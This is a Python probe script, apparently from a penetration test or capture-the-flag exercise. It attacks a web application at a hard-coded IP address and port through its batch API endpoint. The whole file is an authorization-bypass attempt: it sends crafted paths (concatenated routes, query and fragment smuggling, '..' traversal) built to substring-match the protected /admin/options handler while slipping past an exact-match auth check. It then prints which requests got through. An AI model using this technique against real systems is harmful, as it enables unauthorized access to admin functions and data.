# -*- coding: utf-8 -*-
"""Probe: strpos-based route matching (BatchServer.php:32) vs exact auth check.
Idea: a path that strpos-matches /admin/options for handler resolution but is not
exactly /admin/options for the auth gate."""
import json, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
API = "/lp-json/lp/v2"
ADM = API + "/admin/options"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def batch(path, label="", extra=None):
    req = {"path": path}
    if extra:
        req.update(extra)
    r = S.post(BASE + API + "/batch", json={"requests": [req]}, timeout=25)
    try:
        j = r.json()
        b = j["responses"][0]
        print("%-58s -> %s %s" % (label or path, b["status"],
                                  json.dumps(b["body"], ensure_ascii=False)[:200]))
    except Exception:
        print("%-58s -> RAW %s %s" % (label or path, r.status_code,
                                      " ".join(r.text.split())[:220]))


def direct(path, label=""):
    r = S.get(BASE + path, timeout=20)
    print("DIRECT %-50s -> %s %s" % (label or path, r.status_code,
                                     " ".join(r.text.split())[:160]))


cands = [
    (API + "/ping" + ADM, "ping+ADM concat"),
    (API + "/ping?" + ADM, "ping?ADM"),
    (API + "/ping?x=" + ADM, "ping?x=ADM"),
    (API + "/ping#" + ADM, "ping#ADM"),
    (ADM + "?x=/lp-json/lp/v2/posts", "ADM?x=posts"),
    (API + "/posts/.." + ADM, "posts/..ADM"),
    (API + "/posts" + ADM, "posts+ADM"),
    (API + "/tags" + ADM, "tags+ADM"),
    (API + "/ping/x", "ping/x"),
    (API + "/ping/x/y", "ping/x/y"),
    (API + "/ping/admin", "ping/admin"),
    (API + "/ping/admin/options", "ping/admin/options"),
    (API + "/ping" + "/admin/stats", "ping+stats"),
    (API + "/admin/options/x", "ADM/x"),
    (API + "/posts?path=" + ADM, "posts?path=ADM"),
]
for p, lab in cands:
    batch(p, lab)

print()
print("=== direct routing of the same shapes")
for p, lab in cands[:6]:
    direct(p, lab)

print()
print("=== substring match order test: which handler wins when two routes match")
batch(API + "/ping" + API + "/archive?year=2026", "ping+archive")
batch(API + "/archive?year=2026" + API + "/ping", "archive+ping")
batch(API + "/posts" + API + "/tags", "posts+tags")
